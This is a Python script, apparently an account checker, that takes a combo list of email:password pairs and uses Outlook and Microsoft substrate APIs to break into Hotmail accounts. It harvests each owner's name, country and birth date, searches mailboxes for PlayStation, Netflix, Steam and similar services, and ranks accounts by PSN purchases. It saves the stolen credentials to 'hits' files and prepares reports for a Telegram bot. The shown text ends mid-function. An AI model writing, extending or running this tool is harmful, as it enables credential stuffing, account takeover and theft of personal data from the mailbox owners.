sadik  = "\033[0m"  


import requests
import json
import queue
import uuid
import urllib.parse
import user_agent
import os
import datetime
import pyfiglet
import sys
import threading
import re
import time
from concurrent.futures import ThreadPoolExecutor
from colorama import Fore, Style, init


init(autoreset=True)

# Lock for clean output
print_lock = threading.Lock()

# --- NO SECURITY SYSTEM (Simple version) ---
EXPIRY_DATE = datetime.date(2030, 1, 1) 
MY_SIGNATURE = "Al-Mutanabbi"

def check_time_safety():
    try:
        res = requests.get('https://www.google.com', timeout=5)
        date_str = res.headers['Date']
        current_date = datetime.datetime.strptime(date_str, '%a, %d %b %Y %H:%M:%S %Z').date()
        
        if current_date > EXPIRY_DATE:
            with print_lock:
                print(f"{Fore.RED}❌ ERROR: THIS TOOL HAS EXPIRED!")
                print(f"{Fore.YELLOW}Contact the developer: {MY_SIGNATURE}")
            sys.exit()
    except Exception:
        with print_lock:
            print(f"{Fore.RED}❌ SECURITY ERROR: Internet connection required for verification.")
        sys.exit()

check_time_safety()

def display_logo():
    os.system('cls' if os.name == 'nt' else 'clear')
    banner = f"""
{Fore.CYAN}    __  ______  __________  ___  _____    ____ 
{Fore.CYAN}   / / / / __ \/_  __/  |/  / / / /   |  / / / 
{Fore.CYAN}  / /_/ / / / / / / / /|_/ / /_/ / /| | / / /  
{Fore.CYAN} / __  / /_/ / / / / /  / / __  / ___ |/ / /___
{Fore.CYAN}/_/ /_/\____/ /_/ /_/  /_/_/ /_/_/  |_/_/_____/
{Fore.WHITE}--------------------------------------------------
{Fore.YELLOW}          DEVELOPED BY : {Fore.MAGENTA}{MY_SIGNATURE}
{Fore.YELLOW}          EXPIRES ON   : {Fore.RED}{EXPIRY_DATE}
{Fore.WHITE}--------------------------------------------------
    """
    print(banner)

display_logo()

# Ensure directories exist
if not os.path.exists('Results'):
    os.makedirs('Results')
if not os.path.exists('Results/PSN'):
    os.makedirs('Results/PSN')
if not os.path.exists('Results/General'):
    os.makedirs('Results/General')
if not os.path.exists('Results/Custom'):
    os.makedirs('Results/Custom')

# Global Stats
good_count = 0
bad_count = 0
total_checked = 0

# --- MODE SELECTION ---
print(f"\n{Fore.CYAN}🎯 SELECT SCAN MODE:")
print(f"{Fore.YELLOW}[1] GENERAL SCAN (All Services)")
print(f"{Fore.YELLOW}[2] DETAILED PSN SCAN")
print(f"{Fore.YELLOW}[3] CUSTOM DOMAIN SCAN")
mode_choice = input(f"{Fore.GREEN}[+] Enter choice (1, 2 or 3): ").strip()

if mode_choice not in ['1', '2', '3']:
    print(f"{Fore.RED}❌ Invalid choice! Using General Scan.")
    mode_choice = '1'

# Inputs
Tok = input(f'{Fore.YELLOW}[+] Enter your Telegram token : ')
id = input(f'{Fore.YELLOW}[+] Enter your Telegram ID : ')
combo_name = input(f'{Fore.YELLOW}[+] Enter your file Combo : ')
os.system("clear")
print(f"{Fore.CYAN}")
print(pyfiglet.figlet_format("          Hotmail"))
print(f"{sadik}")

# Custom domain input for mode 3
custom_domain = ""
if mode_choice == '3':
    custom_domain = input(f'{Fore.YELLOW}[+] Enter Custom Domain to search (e.g., netflix.com): ').strip()
    if not custom_domain:
        print(f"{Fore.RED}❌ Domain required for custom scan!")
        sys.exit()

# Smart Path Discovery
file_path = combo_name if os.path.exists(combo_name) else os.path.join(os.getcwd(), combo_name)

if not os.path.exists(file_path):
    print(f"{Fore.RED}❌ ERROR: File '{combo_name}' not found!")
    sys.exit()

class HotmailScanner:
    @staticmethod
    def save_to_file(filename, data, folder="Results", append_by=True):
        
        filepath = f"{folder}/{filename}"
        with open(filepath, "a", encoding="utf-8") as f:
            if append_by and not data.endswith(f"\nBy {MY_SIGNATURE}"):
                data += f"\nBy {MY_SIGNATURE}"
            f.write(data + "\n")
    
    @staticmethod
    def get_extended_profile(token, cid):
        """جلب معلومات البروفايل الكاملة - نفس كود SVB"""
        try:
            headers_info = {
                "User-Agent": "Outlook-Android/2.0",
                "Pragma": "no-cache",
                "Accept": "application/json",
                "ForceSync": "false",
                "Authorization": f"Bearer {token}",
                "X-AnchorMailbox": f"CID:{cid}",
                "Host": "substrate.office.com",
                "Connection": "Keep-Alive",
                "Accept-Encoding": "gzip"
            }
            
            profile_url = "https://substrate.office.com/profileb2/v2.0/me/V1Profile"
            
            response = requests.get(profile_url, headers=headers_info, timeout=10)
            
            if response.status_code != 200:
                try:
                    profile_url2 = "https://substrate.office.com/users/v2.0/me"
                    response2 = requests.get(profile_url2, headers=headers_info, timeout=5)
                    if response2.status_code == 200:
                        r = response2.json()
                    else:
                        return {
                            'name': 'Unknown',
                            'country': 'Unknown',
                            'birth_date': 'Unknown',
                            'error': f"API returned {response.status_code}"
                        }
                except:
                    return {
                        'name': 'Unknown',
                        'country': 'Unknown',
                        'birth_date': 'Unknown',
                        'error': 'API failed'
                    }
            else:
                r = response.json()
            
            name = "Unknown"
            try:
                if 'names' in r and isinstance(r['names'], list) and len(r['names']) > 0:
                    name = r['names'][0].get('displayName', 'Unknown')
                
                if name == "Unknown" and 'displayName' in r:
                    name = r['displayName']
                
                if name == "Unknown" and 'givenName' in r and 'surname' in r:
                    name = f"{r['givenName']} {r['surname']}"
                    
                if name == "Unknown" and 'userPrincipalName' in r:
                    name = r['userPrincipalName'].split('@')[0]
            except:
                name = "Unknown"
            
            country = "Unknown"
            try:
                if 'accounts' in r and isinstance(r['accounts'], list) and len(r['accounts']) > 0:
                    country = r['accounts'][0].get('location', 'Unknown')
                
                if country == "Unknown" and 'country' in r:
                    country = r['country']
                
                if country == "Unknown" and 'mailboxSettings' in r and 'timeZone' in r['mailboxSettings']:
                    tz = r['mailboxSettings']['timeZone']
                    if 'Cairo' in tz or 'Egypt' in tz:
                        country = "Egypt"
                    elif 'Riyadh' in tz or 'Saudi' in tz:
                        country = "Saudi Arabia"
                    elif 'Dubai' in tz or 'UAE' in tz:
                        country = "UAE"
                    elif 'Kuwait' in tz:
                        country = "Kuwait"
                    elif 'Qatar' in tz:
                        country = "Qatar"
                    elif 'Bahrain' in tz:
                        country = "Bahrain"
                    elif 'Oman' in tz:
                        country = "Oman"
                    elif 'Jordan' in tz:
                        country = "Jordan"
                    elif 'Lebanon' in tz:
                        country = "Lebanon"
            except:
                country = "Unknown"
            
            birth_date = "Unknown"
            try:
                day = month = year = ""
                json_str = json.dumps(r)
                
                if 'birthDay' in r:
                    day = str(r['birthDay']).strip()
                else:
                    bd_match = re.search(r'"birthDay"\s*:\s*"?(\d{1,2})"?', json_str)
                    if bd_match:
                        day = bd_match.group(1)
                
                if 'birthMonth' in r:
                    month = str(r['birthMonth']).strip()
                else:
                    bm_match = re.search(r'"birthMonth"\s*:\s*"?(\d{1,2})"?', json_str)
                    if bm_match:
                        month = bm_match.group(1)
                
                if 'birthYear' in r:
                    year = str(r['birthYear']).strip()
                else:
                    by_match = re.search(r'"birthYear"\s*:\s*"?(\d{4})"?', json_str)
                    if by_match:
                        year = by_match.group(1)
                
                if (not day or not month or not year) and 'birthDate' in r:
                    bd = r['birthDate']
                    if isinstance(bd, dict):
                        if not day and 'birthDay' in bd:
                            day = str(bd['birthDay']).strip()
                        if not month and 'birthMonth' in bd:
                            month = str(bd['birthMonth']).strip()
                        if not year and 'birthYear' in bd:
                            year = str(bd['birthYear']).strip()
                
                if day and month and year:
                    if len(day) == 1:
                        day = f"0{day}"
                    if len(month) == 1:
                        month = f"0{month}"
                    birth_date = f"{day}/{month}/{year}"
                elif year and month:
                    birth_date = f"{month}/{year}"
                elif year:
                    birth_date = f"{year}"
                    
            except:
                birth_date = "Unknown"
            
            return {
                'name': name,
                'country': country,
                'birth_date': birth_date,
                'raw_data': r
            }
            
        except Exception as e:
            return {
                'name': 'Unknown',
                'country': 'Unknown',
                'birth_date': 'Unknown',
                'error': str(e)
            }

    @staticmethod
    def detect_region_and_translate(message):
        """كشف المنطقة والترجمة - نفس تقنية SVB"""
        try:
            cleaned_message = re.sub(r'[^\x20-\x7E]', '', message)
            
            keywords = {
                "EN": ["Sign-In ID", "Order Number", "PlayStation", "Sony"],
                "AR": ["معرف تسجيل الدخول", "رقم الطلب", "بلاي ستيشن", "سوني"],
                "FR": ["Identifiant de connexion", "Numéro de commande", "PlayStation", "Sony"],
                "ES": ["ID de inicio", "Número de pedido", "PlayStation", "Sony"],
                "DE": ["Anmelde-ID", "Bestellnummer", "PlayStation", "Sony"],
                "IT": ["ID accesso", "Numero dell'ordine", "PlayStation", "Sony"],
                "JP": ["サインインID", "注文番号", "プレイステーション", "ソニー"],
                "KR": ["로그인 ID", "주문 번호", "플레이스테이션", "소니"],
                "CN": ["登录ID", "订单编号", "PlayStation", "索尼"],
                "RU": ["Идентификатор فيхода", "Номер заказа", "PlayStation", "Sony"],
                "PT": ["ID de início", "Número do pedido", "PlayStation", "Sony"],
                "NL": ["Aanmeldings-ID", "Bestelnummer", "PlayStation", "Sony"],
                "TR": ["Giriş Kimliği", "Sipariş Numarası", "PlayStation", "Sony"],
                "PL": ["Identyfikator logowania", "Numer zamówienia", "PlayStation", "Sony"]
            }
            
            detected_region = "EN"
            max_matches = 0
            
            for region, region_keywords in keywords.items():
                matches = sum(1 for keyword in region_keywords if keyword.lower() in cleaned_message.lower())
                if matches > max_matches:
                    max_matches = matches
                    detected_region = region
            
            return detected_region
        except:
            return "EN"

    @staticmethod
    def translate_keyword(region, keyword_type):
        """ترجمة الكلمات الرئيسية - نفس تقنية SVB"""
        translations = {
            "ID_CHANGE": {
                "EN": "Sign-In ID",
                "AR": "معرف تسجيل الدخول",
                "FR": "Identifiant de connexion",
                "ES": "ID de inicio",
                "DE": "Anmelde-ID",
                "IT": "ID accesso",
                "JP": "サインインID",
                "KR": "로그인 ID",
                "CN": "登录ID",
                "RU": "Идентификатор входа",
                "PT": "ID de início",
                "NL": "Aanmeldings-ID",
                "TR": "Giriş Kimliği",
                "PL": "Identyfikator logowania"
            },
            "ID_CHANGE_FULL": {
                "EN": "Sony Sign-In ID Change",
                "AR": "تغيير معرف تسجيل الدخول إلى Sony",
                "FR": "Sony Modification de l'identifiant de connexion",
                "ES": "Sony Cambio de ID de inicio",
                "DE": "Sony Änderung der Anmelde-ID",
                "IT": "Sony Modifica dell'ID di accesso",
                "JP": "Sony サインインIDの変更",
                "KR": "Sony 로그인 ID 변경",
                "CN": "Sony 登录ID更改",
                "RU": "Sony Изменение идентификатора входа",
                "PT": "Sony Alteração da ID de início",
                "NL": "Sony Wijzigen van de aanmeldings-ID",
                "TR": "Sony Giriş Kimliği Değişikliği",
                "PL": "Sony Zmiana identyfikatora logowania"
            },
            "ORDER_KEYWORD": {
                "EN": "PlayStation Order Number",
                "AR": "playstation رقم الطلب",
                "FR": "PlayStation Numéro de commande",
                "ES": "PlayStation Número de pedido",
                "DE": "PlayStation Bestellnummer",
                "IT": "PlayStation Numero dell'ordine",
                "JP": "プレイステーション 注文番号",
                "KR": "플레이스테이션 주문 번호",
                "CN": "PlayStation 订单编号",
                "RU": "PlayStation Номер заказа",
                "PT": "PlayStation Número do pedido",
                "NL": "PlayStation Bestelnummer",
                "TR": "PlayStation Sipariş Numarası",
                "PL": "PlayStation Numer zamówienia"
            },
            "ORDER_COUNT_KEYWORD": {
                "EN": "Order Number",
                "AR": "رقم الطلب",
                "FR": "Numéro de commande",
                "ES": "Número de pedido",
                "DE": "Bestellnummer",
                "IT": "Numero dell'ordine",
                "JP": "注文番号",
                "KR": "주문 번호",
                "CN": "订单编号",
                "RU": "Номер заказа",
                "PT": "Número do pedido",
                "NL": "Bestelnummer",
                "TR": "Sipariş Numarası",
                "PL": "Numer zamówienia"
            }
        }
        
        if keyword_type in translations and region in translations[keyword_type]:
            return translations[keyword_type][region]
        return translations[keyword_type]["EN"]

    @staticmethod
    def extract_online_id_from_emails(search_results):
        """استخراج الـ Online ID من محتوى الإيميلات - تطابق مع SVB"""
        try:
            online_ids = []
            result_text = json.dumps(search_results)
            
            # شرط مهم: يجب أن يكون من نطاق PSN أولاً
            psn_domains = [
                "sony@txn-email.playstation.com",
                "Sony@email.sonyentertainmentnetwork.com",
                "sony@txn-email01.playstation.com",
                "sony@txn-email02.playstation.com",
                "sony@txn-email03.playstation.com"
            ]
            
            has_psn_email = False
            for domain in psn_domains:
                if domain.lower() in result_text.lower():
                    has_psn_email = True
                    break
            
            if not has_psn_email:
                return []
            
            # أنماط البحث - نفس SVB
            patterns = [
                # أنماط Hello + ID
                r'(?i)(?:Hello|Hi|Welcome back|Signed in as)[\s,]+["\']?([a-zA-Z0-9_-]{3,20})["\']?',
                r'(?i)(?:Hello|Hi)[\s,]+([a-zA-Z0-9_-]{3,20})[!,\s]',
                r'(?i)Welcome back[,!\s]+([a-zA-Z0-9_-]{3,20})',
                r'(?i)Signed in as[\s:]+([a-zA-Z0-9_-]{3,20})',
                
                # أنماط PSN ID
                r'(?i)(?:psn[\s_-]*id|online[\s_-]*id|playstation[\s_-]*network[\s_-]*id)[\s:]*["\']?([a-zA-Z0-9_-]{3,20})["\']?',
                r'(?i)your[\s]+(?:psn|online)[\s]*id[\s:]*["\']?([a-zA-Z0-9_-]{3,20})["\']?',
                
                # أنماط الاسم
                r'(?i)["\']([a-zA-Z][a-zA-Z0-9_-]{2,19})["\'][\s]*(?:is your|as your|your)',
                r'(?i)playing as[\s:]*["\']?([a-zA-Z0-9_-]{3,20})["\']?',
                r'(?i)username[\s:]*["\']?([a-zA-Z0-9_-]{3,20})["\']?',
                r'(?i)gamertag[\s:]*["\']?([a-zA-Z0-9_-]{3,20})["\']?',
            ]
            
            for pattern in patterns:
                matches = re.findall(pattern, result_text)
                for match in matches:
                    clean_id = match.strip().strip('"').strip("'").strip()
                    if (3 <= len(clean_id) <= 20 and 
                        not any(word in clean_id.lower() for word in ['null', 'undefined', 'none', 'unknown', 'email', 'password']) and
                        clean_id not in online_ids and
                        not re.match(r'^\d+$', clean_id)):
                        online_ids.append(clean_id)
            
            # البحث في الـ Preview
            if not online_ids:
                previews = re.findall(r'"Preview":"([^"]+)"', result_text)
                for preview in previews:
                    # يجب أن يكون Preview من نطاق PSN
                    is_psn_preview = False
                    for domain in psn_domains:
                        if domain.lower() in preview.lower():
                            is_psn_preview = True
                            break
                    
                    if is_psn_preview:
                        preview_patterns = [
                            r'(?:Hello|Hi)[\s,]+([a-zA-Z0-9_-]{3,20})[!,\s]',
                            r'(?:Welcome back|Signed in as)[\s,]+([a-zA-Z0-9_-]{3,20})',
                            r'([A-Z][a-zA-Z0-9_-]{2,19})[\s]+(?:is|your)'
                        ]
                        
                        for pattern in preview_patterns:
                            matches = re.findall(pattern, preview, re.IGNORECASE)
                            for match in matches:
                                if match and match.lower() not in ['playstation', 'sony', 'store', 'network']:
                                    if match not in online_ids:
                                        online_ids.append(match)
            
            return list(set(online_ids))[:3]  # إرجاع حتى 3 IDs فريدة
        except:
            return []

    @staticmethod
    def detailed_psn_scan(email, password, token, cid):
        """فحص PSN تفصيلي - تطابق كامل مع منطق SVB"""
        try:
            search_url = "https://outlook.live.com/search/api/v2/query"
            
            headers_search = {
                "User-Agent": "Outlook-Android/2.0",
                "Pragma": "no-cache",
                "Accept": "application/json",
                "ForceSync": "false",
                "Authorization": f"Bearer {token}",
                "X-AnchorMailbox": f"CID:{cid}",
                "Host": "substrate.office.com",
                "Connection": "Keep-Alive",
                "Accept-Encoding": "gzip"
            }
            
            # أولاً: البحث عن PSN فقط - تطابق SVB
            payload_psn_only = {
                "Cvid": str(uuid.uuid4()),
                "Scenario": {"Name": "owa.react"},
                "TimeZone": "Egypt Standard Time",
                "TextDecorations": "Off",
                "EntityRequests": [{
                    "EntityType": "Conversation",
                    "ContentSources": ["Exchange"],
                    "Filter": {
                        "Or": [
                            {"Term": {"DistinguishedFolderName": "msgfolderroot"}},
                            {"Term": {"DistinguishedFolderName": "DeletedItems"}},
                            {"Term": {"DistinguishedFolderName": "SentItems"}},
                            {"Term": {"DistinguishedFolderName": "Inbox"}}
                        ]
                    },
                    "From": 0,
                    "Query": {"QueryString": "sony@txn-email.playstation.com OR Sony@email.sonyentertainmentnetwork.com OR sony@txn-email01.playstation.com OR sony@txn-email02.playstation.com OR sony@txn-email03.playstation.com"},
                    "RefiningQueries": None,
                    "Size": 50,
                    "Sort": [
                        {"Field": "Score", "SortDirection": "Desc", "Count": 3},
                        {"Field": "Time", "SortDirection": "Desc"}
                    ],
                    "EnableTopResults": True,
                    "TopResultsCount": 5
                }],
                "LogicalId": str(uuid.uuid4())
            }
            
            response_psn = requests.post(search_url, json=payload_psn_only, headers=headers_search, timeout=15)
            
            if response_psn.status_code != 200:
                return {
                    "has_psn": False,
                    "orders": 0,
                    "id_changed": False,
                    "online_ids": [],
                    "psn_emails_count": 0,
                    "store_count": 0,
                    "found_ids": False,
                    "region": "EN",
                    "account_rank": "NONE"
                }
            
            result_data = response_psn.json()
            result_text = json.dumps(result_data)
            
            # حساب إيميلات PSN - تطابق SVB
            psn_domains = [
                "sony@txn-email.playstation.com",
                "Sony@email.sonyentertainmentnetwork.com",
                "sony@txn-email01.playstation.com",
                "sony@txn-email02.playstation.com",
                "sony@txn-email03.playstation.com"
            ]
            
            total_emails = 0
            for domain in psn_domains:
                total_emails += result_text.lower().count(domain.lower())
            
            # إذا لم يكن هناك إيميلات PSN، نرجع مباشرة
            if total_emails == 0:
                return {
                    "has_psn": False,
                    "orders": 0,
                    "id_changed": False,
                    "online_ids": [],
                    "psn_emails_count": 0,
                    "store_count": 0,
                    "found_ids": False,
                    "region": "EN",
                    "account_rank": "NONE"
                }
            
            # الآن البحث عن Store إذا كان هناك إيميلات PSN
            payload_store = {
                "Cvid": str(uuid.uuid4()),
                "Scenario": {"Name": "owa.react"},
                "TimeZone": "Egypt Standard Time",
                "TextDecorations": "Off",
                "EntityRequests": [{
                    "EntityType": "Conversation",
                    "ContentSources": ["Exchange"],
                    "Filter": {
                        "Or": [
                            {"Term": {"DistinguishedFolderName": "msgfolderroot"}},
                            {"Term": {"DistinguishedFolderName": "DeletedItems"}}
                        ]
                    },
                    "From": 0,
                    "Query": {"QueryString": "PlayStation®Store OR PlayStation™Store"},
                    "RefiningQueries": None,
                    "Size": 25,
                    "Sort": [
                        {"Field": "Score", "SortDirection": "Desc", "Count": 3},
                        {"Field": "Time", "SortDirection": "Desc"}
                    ],
                    "EnableTopResults": True,
                    "TopResultsCount": 3
                }],
                "LogicalId": str(uuid.uuid4())
            }
            
            response_store = requests.post(search_url, json=payload_store, headers=headers_search, timeout=10)
            
            store_count = 0
            if response_store.status_code == 200:
                store_data = response_store.json()
                store_text = json.dumps(store_data)
                store_pattern1_count = store_text.count("PlayStation®Store")
                store_pattern2_count = store_text.count("PlayStation™Store")
                store_count = store_pattern1_count + store_pattern2_count
            
            # حساب عدد الطلبات - نفس معادلة SVB بالضبط
            if store_count > 0:
                orders_count = store_count // 2
            else:
                orders_count = 0
            
            # استخراج رسالة للكشف عن المنطقة
            message_for_region = "Unknown"
            try:
                preview_matches = re.findall(r'"Preview":"([^"]+)"', result_text)
                if preview_matches:
                    # يجب أن يكون من نطاق PSN
                    for preview in preview_matches:
                        is_psn = False
                        for domain in psn_domains:
                            if domain.lower() in preview.lower():
                                is_psn = True
                                break
                        if is_psn:
                            message_for_region = preview
                            break
            except:
                pass
            
            # كشف المنطقة
            detected_region = HotmailScanner.detect_region_and_translate(message_for_region)
            
            # فحص تغيير الـ ID
            id_changed = False
            if total_emails > 0:
                id_change_keyword = HotmailScanner.translate_keyword(detected_region, "ID_CHANGE")
                id_change_full = HotmailScanner.translate_keyword(detected_region, "ID_CHANGE_FULL")
                
                payload_id_change = {
                    "Cvid": str(uuid.uuid4()),
                    "Scenario": {"Name": "owa.react"},
                    "TimeZone": "Egypt Standard Time",
                    "TextDecorations": "Off",
                    "EntityRequests": [{
                        "EntityType": "Conversation",
                        "ContentSources": ["Exchange"],
                        "Filter": {
                            "Or": [
                                {"Term": {"DistinguishedFolderName": "msgfolderroot"}},
                                {"Term": {"DistinguishedFolderName": "DeletedItems"}}
                            ]
                        },
                        "From": 0,
                        "Query": {"QueryString": id_change_full},
                        "RefiningQueries": None,
                        "Size": 25,
                        "Sort": [
                            {"Field": "Score", "SortDirection": "Desc", "Count": 3},
                            {"Field": "Time", "SortDirection": "Desc"}
                        ],
                        "EnableTopResults": True,
                        "TopResultsCount": 3
                    }],
                    "LogicalId": str(uuid.uuid4())
                }
                
                try:
                    id_response = requests.post(search_url, json=payload_id_change, headers=headers_search, timeout=10)
                    if id_response.status_code == 200:
                        id_data = id_response.json()
                        id_text = json.dumps(id_data)
                        
                        # التحقق من وجود ID change في النتائج
                        previews = re.findall(r'"Preview":"([^"]+)"', id_text)
                        for preview in previews:
                            if id_change_keyword and id_change_keyword.lower() in preview.lower():
                                id_changed = True
                                break
                except:
                    pass
            
            # استخراج الـ Online ID - فقط إذا كان هناك إيميلات PSN
            online_ids = []
            if total_emails > 0:
                online_ids = HotmailScanner.extract_online_id_from_emails(result_data)
            
            # تصنيف الحساب بناءً على النتائج
            account_rank = "NONE"
            if total_emails > 0:
                if orders_count >= 5:
                    account_rank = "PREMIUM"
                elif orders_count >= 2:
                    account_rank = "GOOD"
                elif orders_count >= 1 or total_emails >= 3:
                    account_rank = "BASIC"
                elif total_emails >= 1:
                    account_rank = "LOW"
            
            return {
                "has_psn": total_emails > 0,
                "orders": orders_count,
                "id_changed": id_changed,
                "online_ids": online_ids,
                "psn_emails_count": total_emails,
                "store_count": store_count,
                "found_ids": len(online_ids) > 0,
                "region": detected_region,
                "account_rank": account_rank
            }
            
        except Exception as e:
            return {
                "has_psn": False,
                "orders": 0,
                "id_changed": False,
                "online_ids": [],
                "psn_emails_count": 0,
                "store_count": 0,
                "found_ids": False,
                "region": "EN",
                "account_rank": "NONE",
                "error": str(e)
            }

    @staticmethod
    def general_scan(email, password, token, cid):
        """المسح العام لجميع الخدمات"""
        try:
            url_owa = f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0"
            headers_owa = {
                "x-owa-sessionid": f"{cid}",
                "authorization": f"Bearer {token}",
                "user-agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N)",
                "action": "StartupData",
                "origin": "https://outlook.live.com",
                "x-requested-with": "com.microsoft.outlooklite",
            }
            res_owa = requests.post(url_owa, headers=headers_owa, data="").text.lower()

            services = {
                'FACEBOOK': ['facebookmail.com', 'facebook.com'],
                'INSTAGRAM': ['mail.instagram.com'],
                'PUBG': ['pubgmobile.com'],
                'TIKTOK': ['account.tiktok.com'],
                'TWITTER': ['x.com', 'twitter.com'],
                'NETFLIX': ['account.netflix.com', 'netflix.com'],
                'STEAM': ['steampowered.com', 'steam.com'],
                'EPIC_GAMES': ['epicgames.com'],
                'ROBLOX': ['roblox.com'],
                'PLAYSTATION': ['sony@txn-email.playstation.com', 'Sony@email.sonyentertainmentnetwork.com']
            }
            
            found_services = []
            for service_name, domains in services.items():
                for domain in domains:
                    if domain.lower() in res_owa:
                        found_services.append(service_name)
                        break
            
            return found_services
        except:
            return []

    @staticmethod
    def custom_domain_scan(email, password, token, cid, domain):
        """بحث عن نطاق مخصص"""
        try:
            search_url = "https://outlook.live.com/search/api/v2/query"
            
            headers_search = {
                "User-Agent": "Outlook-Android/2.0",
                "Pragma": "no-cache",
                "Accept": "application/json",
                "ForceSync": "false",
                "Authorization": f"Bearer {token}",
                "X-AnchorMailbox": f"CID:{cid}",
                "Host": "substrate.office.com",
                "Connection": "Keep-Alive",
                "Accept-Encoding": "gzip"
            }
            
            payload = {
                "Cvid": str(uuid.uuid4()),
                "Scenario": {"Name": "owa.react"},
                "TimeZone": "Egypt Standard Time",
                "TextDecorations": "Off",
                "EntityRequests": [{
                    "EntityType": "Conversation",
                    "ContentSources": ["Exchange"],
                    "Filter": {
                        "Or": [
                            {"Term": {"DistinguishedFolderName": "msgfolderroot"}},
                            {"Term": {"DistinguishedFolderName": "DeletedItems"}}
                        ]
                    },
                    "From": 0,
                    "Query": {"QueryString": domain},
                    "RefiningQueries": None,
                    "Size": 50,
                    "Sort": [
                        {"Field": "Score", "SortDirection": "Desc", "Count": 3},
                        {"Field": "Time", "SortDirection": "Desc"}
                    ],
                    "EnableTopResults": True,
                    "TopResultsCount": 5
                }],
                "LogicalId": str(uuid.uuid4())
            }
            
            response = requests.post(search_url, json=payload, headers=headers_search, timeout=15)
            
            if response.status_code != 200:
                return {
                    "found": False,
                    "count": 0,
                    "emails": []
                }
            
            result_data = response.json()
            result_text = json.dumps(result_data).lower()
            
            domain_count = result_text.count(domain.lower())
            
            emails = []
            try:
                if 'EntityRequests' in result_data:
                    for entity_request in result_data['EntityRequests']:
                        if 'Results' in entity_request:
                            for result in entity_request['Results']:
                                if 'Sender' in result:
                                    sender = result['Sender']
                                    if 'EmailAddress' in sender:
                                        email_address = sender['EmailAddress']
                                        if 'Address' in email_address:
                                            address = email_address['Address']
                                            if domain.lower() in address.lower():
                                                emails.append(address)
            except:
                pass
            
            return {
                "found": domain_count > 0,
                "count": domain_count,
                "emails": list(set(emails))[:10]
            }
            
        except Exception as e:
            return {
                "found": False,
                "count": 0,
                "emails": [],
                "error": str(e)
            }

    @staticmethod
    def process_and_save(email, password, token, cid, mode, custom_domain=""):
        """معالجة النتائج وحفظها"""
        try:
            profile_info = HotmailScanner.get_extended_profile(token, cid)
            
            info_line = (f"𝗘𝗺𝗮𝗶𝗹: {email} | 𝗽𝗮𝘀𝘀𝘄𝗼𝗿𝗗: {password} | "
                        f"𝗡𝗮𝗺𝗲: {profile_info['name']} | 𝗰𝗼𝘂𝗻𝘁𝗿𝘆: {profile_info['country']} | "
                        f"𝗕𝗶𝗿𝘁𝗗𝗮𝘁𝗲: {profile_info['birth_date']}")
            
            telegram_message = (f"🎯 𝗛𝗜𝗧 𝗙𝗢𝗨𝗡𝗗\n\n"
                              f"📨 𝗘𝗺𝗮𝗶𝗹 : {email}\n"
                              f"🔑 𝗽𝗮𝘀𝘀𝘄𝗼𝗿𝗗 : {password}\n"
                              f"👤 𝗡𝗮𝗺𝗲 : {profile_info['name']}\n"
                              f"🌍 𝗰𝗼𝘂𝗻𝘁𝗿𝘆 : {profile_info['country']}\n"
                              f"🎂 𝗕𝗶𝗿𝘁𝗗𝗮𝘁𝗲 : {profile_info['birth_date']}\n\n")
            
            if mode == '1':  # General Scan
                found_services = HotmailScanner.general_scan(email, password, token, cid)
                
                if found_services:
                    services_str = "\n".join([f"✅ {s}" for s in found_services])
                    telegram_message += f"🔗 Linked Services:\n{services_str}\n\n"
                    
                    for service in found_services:
                        service_filename = f"{service}_By {MY_SIGNATURE}.txt"
                        HotmailScanner.save_to_file(service_filename, info_line, "Results/General", append_by=False)
                    
                    if 'PLAYSTATION' in found_services:
                        psn_details = HotmailScanner.detailed_psn_scan(email, password, token, cid)
                        if psn_details['has_psn'] and psn_details['psn_emails_count'] > 0:
                            psn_info = (f"\n🎮 PlayStation Network Found:\n"
                                       f"   • Region: {psn_details['region']}\n"
                                       f"   • PSN Emails: {psn_details['psn_emails_count']}\n"
                                       f"   • Store Transactions: {psn_details['store_count']}\n"
                                       f"   • Orders: {psn_details['orders']}\n"
                                       f"   • Account Rank: {psn_details['account_rank']}\n")
                            
                            if psn_details['online_ids']:
                                psn_info += f"   • Online ID: {', '.join(psn_details['online_ids'])}\n"
                            
                            if psn_details['id_changed']:
                                psn_info += "   • ⚠️ ID Changed: YES\n"
                            
                            telegram_message += psn_info
                            
                            # حفظ فقط إذا كان فيه إيميلات PSN
                            if psn_details['psn_emails_count'] > 0:
                                psn_details_line = (f"{info_line}\n"
                                                  f"Online ID: {', '.join(psn_details['online_ids']) if psn_details['online_ids'] else 'Not Found'}\n"
                                                  f"Orders: {psn_details['orders']}\n"
                                                  f"ID Changed: {psn_details['id_changed']}\n"
                                                  f"Region: {psn_details['region']}\n"
                                                  f"Account Rank: {psn_details['account_rank']}\n"
                                                  f"{'-'*50}")
                                HotmailScanner.save_to_file(f"PSN_Details_By {MY_SIGNATURE}.txt", psn_details_line, "Results/General", append_by=False)
                
                HotmailScanner.save_to_file(f"General_Hits_By {MY_SIGNATURE}.txt", info_line, "Results/General", append_by=False)
                
            elif mode == '2':  # Detailed PSN Scan
                psn_details = HotmailScanner.detailed_psn_scan(email, password, token, cid)
                
                # حفظ وإرسال فقط إذا كان فيه إيميلات PSN فعلية
                if psn_details['has_psn'] and psn_details['psn_emails_count'] > 0:
                    psn_msg = (f"🎮 PlayStation Network Found!\n"
                              f"   • Region: {psn_details['region']}\n"
                              f"   • PSN Emails: {psn_details['psn_emails_count']}\n"
                              f"   • Store Transactions: {psn_details['store_count']}\n"
                              f"   • Estimated Orders: {psn_details['orders']}\n"
                              f"   • Account Rank: {psn_details['account_rank']}\n")
                    
                    if psn_details['online_ids']:
                        psn_msg += f"   • 🆔 Online ID Found: {', '.join(psn_details['online_ids'])}\n"
                    else:
                        psn_msg += f"   • 🆔 Online ID: Not Found\n"
                    
                    if psn_details['id_changed']:
                        psn_msg += "   • ⚠️ ID Changed: YES\n"
                    
                    telegram_message += psn_msg
                    
                    # حفظ الهيت العام
                    HotmailScanner.save_to_file(f"PSN_Hits_By {MY_SIGNATURE}.txt", f"{email}:{password}", "Results/PSN", append_by=False)
                    
                    # حفظ حسب الرتبة
                    if psn_details['account_rank'] == "PREMIUM":
                        details_file = f"PSN_PREMIUM_By {MY_SIGNATURE}.txt"
                    elif psn_details['account_rank'] == "GOOD":
                        details_file = f"PSN_GOOD_By {MY_SIGNATURE}.txt"
                    elif psn_details['account_rank'] == "BASIC":
                        details_file = f"PSN_BASIC_By {MY_SIGNATURE}.txt"
                    elif psn_details['account_rank'] == "LOW":
                        details_file = f"PSN_LOW_By {MY_SIGNATURE}.txt"
                    else:
                        details_file = f"PSN_NONE_By {MY_SIGNATURE}.txt"
                    
